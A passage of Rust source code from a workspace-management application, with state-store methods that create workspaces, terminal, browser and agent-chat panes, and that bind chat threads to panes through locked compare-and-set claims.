            // `cwd` is a host path that does not exist on this device. It
            // is never used for local FS work (gated behind `attach_only`)
            // — it's here so the workspace header shows the host directory.
            cwd: remote_cwd.clone(),
            git_branch,
            git_ahead: 0,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
            worktree_path: None,
            project_root,
            project_uid,
            workspace_kind,
            protected: false,
            divergent_copy: false,
            pr_number: None,
            pr_state: None,
            pr_url: None,
            pr_head_branch: None,
            prs: Vec::new(),
            base_branch: None,
            provider_kind: None,
            linked_issue: None,
            notifications_muted: false,
            pinned_at: None,
            notification_count: 0,
            latest_agent_state: Some("idle".into()),
            tabs,
            active_tab_id,
            active_surface_id,
            surfaces,
            host_id: Some(host_id),
            remote_cwd: Some(remote_cwd.clone()),
            remote_root,
            attach_only: true,
            imported_snapshot_only: Some(false),
            last_active_at: Some(current_time_ms_signed()),
            last_visited_at: Some(current_time_ms_signed()),
            parent_workspace_id: None,
        });

        snapshot.active_workspace_id = workspace_id.clone();
        snapshot
            .notifications
            .retain(|notification| notification.workspace_id != workspace_id);

        if let Some(chat) = initial_chat {
            // The pane's cwd is the host path too: the provider is spawned
            // there over SSH.
            Self::create_chat_pane_locked(
                snapshot,
                &workspace_id.0,
                Some(chat.provider),
                Some(remote_cwd),
                None,
                Some(chat.thread_id),
            )
            .expect("new workspace accepts its initial chat pane");
        }
        workspace_id
    }

    /// Set the repo-root `protected` flag on a workspace (used by the
    /// adopt path to mark a freshly-pulled repo root protected without
    /// recomputing its `project_uid`, which would diverge for
    /// local-only repos — see `set_workspace_project_identity`).
    pub fn set_workspace_protected(&self, workspace_id: &str, protected: bool) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        {
            workspace.protected = protected;
        }
    }

    pub fn create_workspace_with_layout(
        &self,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
    ) -> WorkspaceId {
        self.create_workspace_with_layout_with_selection(cwd_path, layout, true)
    }

    pub fn create_workspace_with_layout_with_selection(
        &self,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
        select: bool,
    ) -> WorkspaceId {
        self.create_workspace_with_layout_reserved(cwd_path, layout, select, None)
    }

    /// Create a workspace under `reserved` (from [`Self::reserve_workspace_id`])
    /// when given, so a receipt admitted earlier names it. Idempotent on the
    /// id: when a workspace already holds it, nothing is created and that id
    /// is returned.
    pub fn create_workspace_with_layout_reserved(
        &self,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
        select: bool,
        reserved: Option<WorkspaceId>,
    ) -> WorkspaceId {
        match self.open_or_create_workspace(cwd_path, layout, select, reserved, |_| None) {
            WorktreeWorkspaceClaim::Adopted(id) => WorkspaceId(id),
            WorktreeWorkspaceClaim::Created(id) => id,
        }
    }

    /// Atomically return a live workspace for an open, or create one at
    /// `cwd_path` under `reserved` — one acquisition of the state lock. The
    /// workspace `reserved` already names is returned first (a retry), then
    /// the one `probe` finds (the folder already open). With the lookup and
    /// the insert as separate acquisitions, two concurrent opens of one
    /// folder could both find nothing and both insert, each then starting
    /// terminals and setup scripts in it.
    ///
    /// `probe` runs under the state lock: it reads the snapshot and may
    /// resolve paths on disk, as finding an open folder does, but must not
    /// touch this store or take any other lock. A returned workspace keeps
    /// the focus as it is; the caller selects it.
    pub fn open_or_create_workspace<F>(
        &self,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
        select: bool,
        reserved: Option<WorkspaceId>,
        probe: F,
    ) -> WorktreeWorkspaceClaim
    where
        F: FnOnce(&AppStateSnapshot) -> Option<String>,
    {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(existing) = reserved
            .as_ref()
            .filter(|id| snapshot.workspaces.iter().any(|w| &w.workspace_id == *id))
        {
            return WorktreeWorkspaceClaim::Adopted(existing.0.clone());
        }
        if let Some(existing) = probe(&snapshot) {
            return WorktreeWorkspaceClaim::Adopted(existing);
        }
        let workspace_id = reserved.unwrap_or_else(Self::reserve_workspace_id);
        WorktreeWorkspaceClaim::Created(Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            Self::create_workspace_with_layout_locked_with_id(
                snapshot,
                cwd_path,
                layout,
                workspace_id,
            )
        }))
    }

    /// Body of [`Self::create_workspace_with_layout`], factored out so
    /// callers that already hold the state lock (the atomic
    /// adopt-or-create path) can insert without re-locking. The caller picks
    /// the id: a fresh one, or one reserved before the workspace existed.
    fn create_workspace_with_layout_locked_with_id(
        snapshot: &mut AppStateSnapshot,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
        workspace_id: WorkspaceId,
    ) -> WorkspaceId {
        // Empty layout short-circuits to the same shape
        // `create_empty_workspace_at_path` produces: no tabs, no
        // surfaces, no terminal sessions. Callers (e.g. the inline
        // chat-worktree flow) fill the workspace with their own pane
        // afterward via `agent_chat_create_pane`.
        if matches!(layout, WorkspacePresetLayout::Empty) {
            return Self::create_empty_workspace_at_path_locked_with_id(
                snapshot,
                cwd_path,
                workspace_id,
            );
        }

        let surface_id = SurfaceId(next_id("surface"));
        let cwd = cwd_path.display().to_string();
        let shell = env::var("SHELL").ok();
        let workspace_index = snapshot.workspaces.len() + 1;
        let base_terminal_index = snapshot.terminal_sessions.len() + 1;
        let shell_count = layout_shell_count(&layout);
        let mut session_ids = Vec::with_capacity(shell_count);

        for offset in 0..shell_count {
            let session_id = SessionId(next_id("session"));
            snapshot.terminal_sessions.push(TerminalSessionSnapshot {
                session_id: session_id.clone(),
                daemon_unused: true,
                restore_predecessor_session_id: None,
                title: format!("Terminal {}", base_terminal_index + offset),
                shell: shell.clone(),
                cwd: cwd.clone(),
                cols: 80,
                rows: 24,
                state: TerminalSessionState::Starting,
                last_message: Some("Preparing shell session".into()),
                exit_code: None,
                original_command: None,
                adapter_captures: Default::default(),
            });
            session_ids.push(session_id);
        }

        let mut browser = None;
        if matches!(layout, WorkspacePresetLayout::ShellBrowser) {
            let browser_id = BrowserId(next_id("browser"));
            let browser_title = format!("Browser {}", snapshot.browser_sessions.len() + 1);
            snapshot.browser_sessions.push(BrowserSessionSnapshot {
                browser_id: browser_id.clone(),
                title: browser_title,
                current_url: Some(DEFAULT_BROWSER_URL.into()),
                history: vec![DEFAULT_BROWSER_URL.into()],
                history_index: 0,
                is_loading: false,
                last_error: None,
                agent_session_name: None,
            });
            browser = Some(browser_id);
        }

        let root = build_workspace_layout(&layout, &session_ids, browser.as_ref());
        let active_pane_id =
            rightmost_leaf_pane_id(&root).unwrap_or_else(|| PaneId(next_id("pane")));

        let default_tab_id = next_id("tab");
        snapshot.workspaces.push(WorkspaceSnapshot {
            workspace_id: workspace_id.clone(),
            is_git: true,
            title: Self::default_workspace_title(&cwd_path, workspace_index),
            workspace_type: WorkspaceType::Standard,
            cwd,
            git_branch: None,
            git_ahead: 0,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
            worktree_path: None,
            project_root: None,
            project_uid: None,
            workspace_kind: None,
            protected: false,
            divergent_copy: false,
            pr_number: None,
            pr_state: None,
            pr_url: None,
            pr_head_branch: None,
            prs: Vec::new(),
            base_branch: None,
            provider_kind: None,
            linked_issue: None,
            notifications_muted: false,
            pinned_at: None,
            notification_count: 0,
            latest_agent_state: Some("idle".into()),
            tabs: vec![TabSnapshot {
                tab_id: default_tab_id.clone(),
                kind: TabKind::Terminal,
                title: "Terminal".into(),
                surface_id: Some(surface_id.clone()),
                browser_id: None,
                icon: None,
            }],
            active_tab_id: default_tab_id,
            active_surface_id: surface_id.clone(),
            surfaces: vec![SurfaceSnapshot {
                surface_id,
                title: "Main Surface".into(),
                active_pane_id,
                root,
            }],
            host_id: None,
            remote_cwd: None,
            remote_root: None,
            attach_only: false,
            imported_snapshot_only: Some(false),
            last_active_at: Some(current_time_ms_signed()),
            last_visited_at: Some(current_time_ms_signed()),
            parent_workspace_id: None,
        });

        snapshot.active_workspace_id = workspace_id.clone();
        snapshot
            .notifications
            .retain(|notification| notification.workspace_id != workspace_id);
        workspace_id
    }

    /// Atomically either adopt the live workspace `probe` finds, or create a
    /// new one at `cwd_path` with its worktree claim (`worktree_path` +
    /// `title`) already stamped — all under ONE acquisition of the state
    /// lock.
    ///
    /// This is the linearization point for the duplicate-worktree guard:
    /// with lookup and insert as separate lock acquisitions, two concurrent
    /// `create_worktree_workspace` calls for the same path could both probe
    /// empty and both insert — exactly the two-workspaces/one-checkout state
    /// the guard exists to prevent. Stamping `worktree_path` inside the same
    /// critical section matters for the same reason: it is the claim a
    /// concurrent creator's probe matches on.
    ///
    /// `probe` runs under the state lock; it must only read the snapshot and
    /// must not touch this store (or any other lock). The slow work around a
    /// worktree creation (`git worktree add`, git-info population, PTY
    /// spawning) stays outside — only the check+insert is serialized here.
    pub fn adopt_or_create_worktree_workspace<F>(
        &self,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
        worktree_path: String,
        title: String,
        probe: F,
    ) -> WorktreeWorkspaceClaim
    where
        F: FnOnce(&AppStateSnapshot) -> Option<String>,
    {
        self.adopt_or_create_worktree_workspace_with_selection(
            cwd_path,
            layout,
            worktree_path,
            title,
            probe,
            true,
            None,
            None,
        )
        .0
    }

    /// [`Self::adopt_or_create_worktree_workspace`] with explicit focus, an
    /// optional first chat pane, and an optional `reserved` id for the new
    /// workspace. A checkout `probe` finds is adopted and the reservation
    /// goes unused. A reservation that already names a live workspace is
    /// returned as adopted, so retrying under the same id never duplicates.
    /// Returns the first terminal tab ID from the new workspace while the
    /// creation lock is held; later tab changes cannot substitute a target.
    #[allow(clippy::too_many_arguments)]
    pub fn adopt_or_create_worktree_workspace_with_selection<F>(
        &self,
        cwd_path: PathBuf,
        layout: WorkspacePresetLayout,
        worktree_path: String,
        title: String,
        probe: F,
        select: bool,
        initial_chat: Option<InitialChatPane>,
        reserved: Option<WorkspaceId>,
    ) -> (WorktreeWorkspaceClaim, Option<String>)
    where
        F: FnOnce(&AppStateSnapshot) -> Option<String>,
    {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            if let Some(existing_id) = probe(&snapshot) {
                return (WorktreeWorkspaceClaim::Adopted(existing_id), None);
            }
            if let Some(existing) = reserved
                .as_ref()
                .filter(|id| snapshot.workspaces.iter().any(|w| &w.workspace_id == *id))
            {
                return (WorktreeWorkspaceClaim::Adopted(existing.0.clone()), None);
            }
            let workspace_id = Self::create_workspace_with_layout_locked_with_id(
                snapshot,
                cwd_path,
                layout,
                reserved.unwrap_or_else(Self::reserve_workspace_id),
            );
            if let Some(workspace) = snapshot
                .workspaces
                .iter_mut()
                .find(|w| w.workspace_id == workspace_id)
            {
                workspace.worktree_path = Some(worktree_path);
                workspace.title = title;
            }
            if let Some(chat) = initial_chat {
                let cwd = snapshot
                    .workspaces
                    .iter()
                    .find(|w| w.workspace_id == workspace_id)
                    .map(|w| w.cwd.clone());
                Self::create_chat_pane_locked(
                    snapshot,
                    &workspace_id.0,
                    Some(chat.provider),
                    cwd,
                    None,
                    Some(chat.thread_id),
                )
                .expect("new workspace accepts its initial chat pane");
            }
            let initial_tab_id = snapshot
                .workspaces
                .iter()
                .find(|workspace| workspace.workspace_id == workspace_id)
                .and_then(|workspace| {
                    workspace
                        .tabs
                        .iter()
                        .find(|tab| matches!(&tab.kind, TabKind::Terminal))
                })
                .map(|tab| tab.tab_id.clone());
            (WorktreeWorkspaceClaim::Created(workspace_id), initial_tab_id)
        })
    }

    pub fn create_browser_pane(
        &self,
        pane_id: &str,
        url: Option<&str>,
    ) -> Result<(PaneId, BrowserId), String> {
        self.create_browser_pane_with_selection(pane_id, url, true)
    }

    pub fn create_browser_pane_with_selection(
        &self,
        pane_id: &str,
        url: Option<&str>,
        select: bool,
    ) -> Result<(PaneId, BrowserId), String> {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            let (workspace_index, surface_index) =
                find_pane_location(&snapshot.workspaces, pane_id)
                    .ok_or_else(|| format!("No pane found for {pane_id}"))?;

            let browser_id = BrowserId(next_id("browser"));
            let new_pane_id = PaneId(next_id("pane"));
            let split_pane_id = PaneId(next_id("pane"));
            let title = format!("Browser {}", snapshot.browser_sessions.len() + 1);
            let initial_url = url.unwrap_or(DEFAULT_BROWSER_URL).to_string();

            snapshot.browser_sessions.push(BrowserSessionSnapshot {
                browser_id: browser_id.clone(),
                title: title.clone(),
                current_url: Some(initial_url.clone()),
                history: vec![initial_url],
                history_index: 0,
                is_loading: false,
                last_error: None,
                agent_session_name: None,
            });

            let workspace = snapshot
                .workspaces
                .get_mut(workspace_index)
                .ok_or_else(|| "Workspace disappeared while creating browser pane".to_string())?;
            let surface = workspace
                .surfaces
                .get_mut(surface_index)
                .ok_or_else(|| "Surface disappeared while creating browser pane".to_string())?;

            let inserted = insert_split_at_pane(
                &mut surface.root,
                pane_id,
                split_pane_id,
                SplitDirection::Horizontal,
                PaneNodeSnapshot::Browser {
                    pane_id: new_pane_id.clone(),
                    browser_id: browser_id.clone(),
                    title,
                },
            );

            if !inserted {
                return Err(format!("Failed to create browser pane next to {pane_id}"));
            }

            workspace.active_surface_id = surface.surface_id.clone();
            surface.active_pane_id = new_pane_id.clone();
            snapshot.active_workspace_id = workspace.workspace_id.clone();

            Ok((new_pane_id, browser_id))
        })
    }

    /// Spawn a new agent-chat pane inside the given workspace.
    ///
    /// Pane tree behavior mirrors [`create_browser_pane`](Self::create_browser_pane):
    /// the new pane is inserted by splitting the workspace's currently
    /// active pane horizontally. Returns the new [`PaneId`] on success.
    ///
    /// This method does not consult the `enable_agent_chat` feature
    /// flag — callers (the Tauri command layer) are responsible for
    /// gating. Keeping the flag check at the command boundary keeps
    /// state-level operations reusable from tests that bypass the flag.
    ///
    /// `thread_id` binds the pane at creation time. Passing it is how a
    /// caller that already minted a thread id keeps the pane from ever
    /// being observable unbound, and makes the call idempotent: a pane in
    /// this workspace already bound to that thread is returned unchanged.
    pub fn create_agent_chat_pane(
        &self,
        workspace_id: &str,
        provider: Option<crate::agent_provider::ProviderKind>,
        cwd: Option<String>,
        launch_mode: Option<crate::presets::LaunchMode>,
        thread_id: Option<String>,
    ) -> Result<PaneId, String> {
        self.create_or_reuse_agent_chat_pane(workspace_id, provider, cwd, launch_mode, thread_id)
            .map(|(pane_id, _)| pane_id)
    }

    /// [`create_agent_chat_pane`](Self::create_agent_chat_pane) plus a flag
    /// telling the caller whether a pane node was actually inserted. `false`
    /// means an existing pane already owned `thread_id` and was returned
    /// as-is. It does NOT mean the snapshot is unchanged: reuse still
    /// activates the pane it returns, so callers must publish either way.
    pub fn create_or_reuse_agent_chat_pane(
        &self,
        workspace_id: &str,
        provider: Option<crate::agent_provider::ProviderKind>,
        cwd: Option<String>,
        launch_mode: Option<crate::presets::LaunchMode>,
        thread_id: Option<String>,
    ) -> Result<(PaneId, bool), String> {
        self.create_or_reuse_agent_chat_pane_with_selection(
            workspace_id,
            provider,
            cwd,
            launch_mode,
            thread_id,
            true,
        )
    }

    pub fn create_or_reuse_agent_chat_pane_with_selection(
        &self,
        workspace_id: &str,
        provider: Option<crate::agent_provider::ProviderKind>,
        cwd: Option<String>,
        launch_mode: Option<crate::presets::LaunchMode>,
        thread_id: Option<String>,
        select: bool,
    ) -> Result<(PaneId, bool), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let desktop_selection = snapshot.active_workspace_id.clone();
        let workspace_selection = (!select).then(|| snapshot.workspaces.iter().find(|w|w.workspace_id.0==workspace_id).map(|w|(
            w.active_tab_id.clone(),w.active_surface_id.clone(),
            w.surfaces.iter().map(|s|(s.surface_id.clone(),s.active_pane_id.clone())).collect::<Vec<_>>()
        ))).flatten();
        let result = Self::create_chat_pane_locked(
            &mut snapshot,
            workspace_id,
            provider,
            cwd,
            launch_mode,
            thread_id,
        );
        if !select
            && (desktop_selection.0.is_empty()
                || snapshot
                    .workspaces
                    .iter()
                    .any(|w| w.workspace_id == desktop_selection))
        {
            snapshot.active_workspace_id = desktop_selection;
        }
        if let Some((tab,surface,panes)) = workspace_selection {
            if let Some(workspace) = snapshot.workspaces.iter_mut().find(|w|w.workspace_id.0==workspace_id) {
                // A background launch must preserve selection inside the
                // workspace too. Leave a first-ever surface selected.
                if workspace.tabs.iter().any(|t|t.tab_id==tab) {workspace.active_tab_id=tab;}
                if workspace.surfaces.iter().any(|s|s.surface_id==surface) {workspace.active_surface_id=surface;}
                for (surface,pane) in panes {
                    if let Some(existing)=workspace.surfaces.iter_mut().find(|s|s.surface_id==surface) {existing.active_pane_id=pane;}
                }
            }
        }
        result
    }

    fn create_chat_pane_locked(
        snapshot: &mut AppStateSnapshot,
        workspace_id: &str,
        provider: Option<crate::agent_provider::ProviderKind>,
        cwd: Option<String>,
        launch_mode: Option<crate::presets::LaunchMode>,
        thread_id: Option<String>,
    ) -> Result<(PaneId, bool), String> {
        let workspace_index = snapshot
            .workspaces
            .iter()
            .position(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        // Bind-at-create is idempotent on the thread id. Two clients sharing
        // one backend can promote the same draft concurrently; the second
        // call must land on the SAME pane instead of cloning it. Every
        // surface of the workspace is searched, not just the active one: the
        // pane may already live in another tab.
        if let Some(thread_id) = thread_id.as_deref() {
            let workspace = snapshot
                .workspaces
                .get_mut(workspace_index)
                .ok_or_else(|| "Workspace disappeared while creating chat pane".to_string())?;
            let existing = workspace.surfaces.iter().find_map(|surface| {
                find_agent_chat_pane_id(&surface.root, thread_id)
                    .map(|pane_id| (surface.surface_id.clone(), pane_id))
            });
            if let Some((surface_id, existing_pane_id)) = existing {
                // Reuse still has to put the pane on screen, exactly as the
                // create path below does. Otherwise a `NewTab` launch that
                // reuses an existing pane resolves to a pane sitting in some
                // other tab and the user is left looking at an unrelated one.
                if let Some(surface) = workspace
                    .surfaces
                    .iter_mut()
                    .find(|surface| surface.surface_id == surface_id)
                {
                    surface.active_pane_id = existing_pane_id.clone();
                }
                if let Some(tab_id) = workspace
                    .tabs
                    .iter()
                    .find(|tab| tab.surface_id.as_ref() == Some(&surface_id))
                    .map(|tab| tab.tab_id.clone())
                {
                    workspace.active_tab_id = tab_id;
                }
                workspace.active_surface_id = surface_id;
                let active_workspace_id = workspace.workspace_id.clone();
                snapshot.active_workspace_id = active_workspace_id;
                return Ok((existing_pane_id, false));
            }
        }

        let new_pane_id = PaneId(next_id("pane"));
        let split_pane_id = PaneId(next_id("pane"));
        let title = "Agent Chat".to_string();
        // Publish the binding in the SAME mutation that publishes the pane:
        // a pane that is observable while still unbound is a pane another
        // client can claim out from under the session that is starting.
        let new_node = PaneNodeSnapshot::AgentChat {
            pane_id: new_pane_id.clone(),
            title,
            thread_id,
            provider,
            cwd,
        };

        let workspace = snapshot
            .workspaces
            .get_mut(workspace_index)
            .ok_or_else(|| "Workspace disappeared while creating chat pane".to_string())?;

        // Force a fresh tab+surface when the caller explicitly asks
        // for `NewTab`. Without this the existing surface check below
        // would split the active pane on a populated workspace —
        // which is the right default for materialise / sidebar paths
        // (the chat IS the workspace) but wrong when a Chat Agent
        // preset button is clicked on a workspace the user is already
        // working in: clicking the button should mirror CLI presets
        // (new tab on plain click, split on shift+click), not always
        // split.
        let force_new_tab = matches!(launch_mode, Some(crate::presets::LaunchMode::NewTab));

        // Find the active surface. If the workspace has no surfaces
        // (empty workspace state) OR the caller wants a new tab,
        // create a fresh surface carrying the new chat pane as its
        // only child. Otherwise split at the active pane, mirroring
        // browser/terminal pane insertion.
        if workspace.surfaces.is_empty() || force_new_tab {
            let surface_id = SurfaceId(next_id("surface"));
            let tab_id = next_id("tab");
            workspace.tabs.push(TabSnapshot {
                tab_id: tab_id.clone(),
                kind: TabKind::Terminal,
                title: "Agent Chat".into(),
                surface_id: Some(surface_id.clone()),
                browser_id: None,
                icon: None,
            });
            workspace.active_tab_id = tab_id;
            workspace.active_surface_id = surface_id.clone();
            workspace.surfaces.push(SurfaceSnapshot {
                surface_id,
                title: "Agent Chat".into(),
                active_pane_id: new_pane_id.clone(),
                root: new_node,
            });
            let active_workspace_id = workspace.workspace_id.clone();
            snapshot.active_workspace_id = active_workspace_id;
            return Ok((new_pane_id, true));
        }

        let active_surface_id = workspace.active_surface_id.clone();
        let surface_index = workspace
            .surfaces
            .iter()
            .position(|s| s.surface_id == active_surface_id)
            .unwrap_or(0);
        let surface = workspace
            .surfaces
            .get_mut(surface_index)
            .ok_or_else(|| "Workspace has no usable surface".to_string())?;

        let target_pane_id = surface.active_pane_id.clone();
        let inserted = insert_split_at_pane(
            &mut surface.root,
            &target_pane_id.0,
            split_pane_id,
            SplitDirection::Horizontal,
            new_node,
        );
        if !inserted {
            return Err(format!(
                "Failed to create agent_chat pane next to {}",
                target_pane_id.0
            ));
        }

        surface.active_pane_id = new_pane_id.clone();
        let surface_id = surface.surface_id.clone();
        workspace.active_surface_id = surface_id;
        let active_workspace_id = workspace.workspace_id.clone();
        snapshot.active_workspace_id = active_workspace_id;

        Ok((new_pane_id, true))
    }

    /// Open a chat pane bound to `thread_id` in its own tab, placed after
    /// the tab that holds `beside_thread_id` and any tabs right after it
    /// that hold one of `siblings` (so a chat's delegated tabs read in the
    /// order they were started), WITHOUT moving the user's focus: the active
    /// workspace, tab and surface are exactly what they were. The tab and
    /// surface are titled `title` (inactive tabs show the tab title). One
    /// locked mutation, so no client ever observes the new tab focused. Used
    /// for delegated chats, which run in the background next to the chat
    /// that started them.
    ///
    /// Bind-at-create stays idempotent: a pane already bound to `thread_id`
    /// is reused (and left where it is) instead of cloned.
    #[allow(clippy::too_many_arguments)]
    pub fn create_background_chat_tab(
        &self,
        workspace_id: &str,
        provider: crate::agent_provider::ProviderKind,
        cwd: Option<String>,
        thread_id: &str,
        beside_thread_id: &str,
        siblings: &[String],
        title: &str,
    ) -> Result<PaneId, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let index = snapshot
            .workspaces
            .iter()
            .position(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;
        let active_workspace_id = snapshot.active_workspace_id.clone();
        let workspace = &snapshot.workspaces[index];
        let focus = (
            workspace.active_tab_id.clone(),
            workspace.active_surface_id.clone(),
        );
        let (pane_id, created) = Self::create_chat_pane_locked(
            &mut snapshot,
            workspace_id,
            Some(provider),
            cwd,
            Some(crate::presets::LaunchMode::NewTab),
            Some(thread_id.to_string()),
        )?;
        snapshot.active_workspace_id = active_workspace_id;
        let workspace = &mut snapshot.workspaces[index];
        // Keep the workspace's own selection too, unless it had none: the
        // first chat in an empty workspace stays selected, or opening the
        // workspace would show nothing.
        let (tab, surface) = focus;
        if workspace.tabs.iter().any(|t| t.tab_id == tab) {
            workspace.active_tab_id = tab;
        }
        if workspace.surfaces.iter().any(|s| s.surface_id == surface) {
            workspace.active_surface_id = surface;
        }
        if !created {
            return Ok(pane_id);
        }
        // `NewTab` appended the tab and its surface: title both, and move the
        // tab after the parent's tab and its earlier siblings.
        let Some(mut new_tab) = workspace.tabs.pop() else {
            return Ok(pane_id);
        };
        new_tab.title = title.to_string();
        if let Some(surface) = workspace.surfaces.last_mut() {
            surface.title = title.to_string();
        }
        let holds = |tab: &TabSnapshot, thread: &str| {
            workspace.surfaces.iter().any(|surface| {
                tab.surface_id.as_ref() == Some(&surface.surface_id)
                    && find_agent_chat_pane_id(&surface.root, thread).is_some()
            })
        };
        let is_sibling = |tab: &TabSnapshot| siblings.iter().any(|sibling| holds(tab, sibling));
        let tabs = &workspace.tabs;
        let insert_at = match tabs.iter().position(|tab| holds(tab, beside_thread_id)) {
            Some(parent) => {
                let rest = &tabs[parent + 1..];
                parent + 1 + rest.iter().take_while(|tab| is_sibling(tab)).count()
            }
            None => tabs.len(),
        };
        workspace.tabs.insert(insert_at, new_tab);
        Ok(pane_id)
    }

    pub fn materialize_chat_workspace(
        &self,
        cwd: PathBuf,
        chat: InitialChatPane,
        select: bool,
    ) -> WorkspaceId {
        let mut snapshot = self.inner.lock().unwrap();
        let desktop_selection = snapshot.active_workspace_id.clone();
        let workspace_id = Self::create_empty_workspace_at_path_locked(&mut snapshot, cwd.clone());
        // A new empty workspace always accepts its first pane.
        Self::create_chat_pane_locked(
            &mut snapshot,
            &workspace_id.0,
            Some(chat.provider),
            Some(cwd.display().to_string()),
            None,
            Some(chat.thread_id),
        )
        .expect("new workspace accepts its initial chat pane");
        if !select {
            snapshot.active_workspace_id = desktop_selection;
        }
        workspace_id
    }

    /// Return the [`ThreadId`] bound to the given chat pane, if any.
    pub fn agent_chat_thread_id(&self, pane_id: &str) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        for workspace in &snapshot.workspaces {
            for surface in &workspace.surfaces {
                if let Some(tid) = agent_chat_thread_for_pane(&surface.root, pane_id) {
                    return tid;
                }
            }
        }
        None
    }

    /// Store a [`ThreadId`] on an existing chat pane. Returns true on
    /// success. A no-op on non-chat panes or unknown pane ids.
    pub fn set_agent_chat_thread_id(
        &self,
        pane_id: &str,
        new_thread_id: Option<String>,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        for workspace in &mut snapshot.workspaces {
            for surface in &mut workspace.surfaces {
                if assign_agent_chat_thread(&mut surface.root, pane_id, &new_thread_id) {
                    return true;
                }
            }
        }
        false
    }

    /// Compare-and-set the pane's `(provider, thread_id)` binding.
    ///
    /// This is the ONLY way a live session may take ownership of a chat
    /// pane. Desktop and remote clients share one backend and one snapshot,
    /// so an unconditional overwrite lets a second client's auto-start
    /// silently steal a pane whose session is still spawning, orphaning the
    /// first client's CLI process. The compare-and-set runs under the single
    /// state lock and accepts only when:
    ///
    /// * the pane is still unbound, or
    /// * it is already bound to `thread_id` (idempotent restart), or
    /// * `expected_thread` matches the current binding (an explicit rebind
    ///   by a caller that knows which thread it is replacing).
    ///
    /// Anything else is a conflict and the pane is left untouched. The
    /// returned claim carries the binding it replaced so a failed provider
    /// spawn can roll back with
    /// [`release_agent_chat_pane_claim`](Self::release_agent_chat_pane_claim)
    /// and the caller can stop a rebound thread's stale session.
    pub fn claim_agent_chat_pane(
        &self,
        pane_id: &str,
        provider: crate::agent_provider::ProviderKind,
        thread_id: &str,
        expected_thread: Option<&str>,
    ) -> Result<AgentChatPaneClaim, PaneClaimConflict> {
        self.claim_agent_chat_pane_checked(
            pane_id,
            provider,
            thread_id,
            expected_thread,
            |_| Ok(()),
        )
    }

    /// Validate both threads while holding the same lock as the binding CAS.
    /// Callers checking database provenance use the state -> database lock order,
    /// also used by import_local_sessions; never a provider-dependent lookup.
    pub(crate) fn claim_agent_chat_pane_checked(
        &self,
        pane_id: &str,
        provider: crate::agent_provider::ProviderKind,
        thread_id: &str,
        expected_thread: Option<&str>,
        check_live: impl Fn(&str) -> Result<(), String>,
    ) -> Result<AgentChatPaneClaim, PaneClaimConflict> {
        let mut snapshot = self.inner.lock().unwrap();
        let validate = |thread: &str| {
            crate::local_session_import::require_live_thread(thread)
                .and_then(|()| check_live(thread))
                .map_err(PaneClaimConflict::ReadOnly)
        };
        validate(thread_id)?;
        let binding = snapshot
            .workspaces
            .iter_mut()
            .flat_map(|workspace| workspace.surfaces.iter_mut())
            .find_map(|surface| agent_chat_binding_mut(&mut surface.root, pane_id));
        let Some((current_provider, current_thread)) = binding else {
            return Err(PaneClaimConflict::PaneNotFound {
                pane_id: pane_id.to_string(),
            });
        };

        if let Some(current) = current_thread.as_deref() {
            validate(current)?;
            let accepted = current == thread_id || expected_thread == Some(current);
            if !accepted {
                return Err(PaneClaimConflict::PaneAlreadyBound {
                    pane_id: pane_id.to_string(),
                    thread_id: current.to_string(),
                    provider: *current_provider,
                });
            }
        }

        let previous = (*current_provider, current_thread.clone());
        let changed = previous != (Some(provider), Some(thread_id.to_string()));
        *current_provider = Some(provider);
        *current_thread = Some(thread_id.to_string());
        Ok(AgentChatPaneClaim { previous, changed })
    }

    /// Restore the binding a claim replaced. Used when the provider spawn
    /// fails after the claim landed, so the pane does not stay bound to a
    /// thread that has no session behind it.
    ///
    /// Compare-and-set, exactly like the claim it undoes: the rollback only
    /// applies while the pane still carries `(provider, thread_id)` — the
    /// binding this claim wrote. A spawn can take long enough for another
    /// client to legitimately rebind the pane in the meantime, and writing
    /// `previous` back over that would resurrect a dead thread on top of a
    /// live one. Returns false when the pane is gone (closed while the
    /// provider was starting) or has already moved on, in which case the
    /// newer binding is left exactly as it is.
    pub fn release_agent_chat_pane_claim(
        &self,
        pane_id: &str,
        provider: crate::agent_provider::ProviderKind,
        thread_id: &str,
        previous: (Option<crate::agent_provider::ProviderKind>, Option<String>),
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let binding = snapshot
            .workspaces
            .iter_mut()
            .flat_map(|workspace| workspace.surfaces.iter_mut())
            .find_map(|surface| agent_chat_binding_mut(&mut surface.root, pane_id));
        let Some((current_provider, current_thread)) = binding else {
            return false;
        };
        if *current_provider != Some(provider) || current_thread.as_deref() != Some(thread_id) {
            return false;
        }
        *current_provider = previous.0;
        *current_thread = previous.1;
        true
    }

    pub fn rename_workspace(&self, workspace_id: &str, title: String) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            workspace.title = title;
            return true;
        }
        false
    }

    /// Assign (or clear) the host this workspace runs on. `None`
    /// means local. Used by the DevicePicker pill at workspace
    /// create time and by the future "Push to host" / "Pull back"
    /// actions. Returns Err with a clear message if the workspace
    /// id isn't found so the frontend can surface it.
    pub fn set_workspace_host_id(
        &self,
        workspace_id: &str,
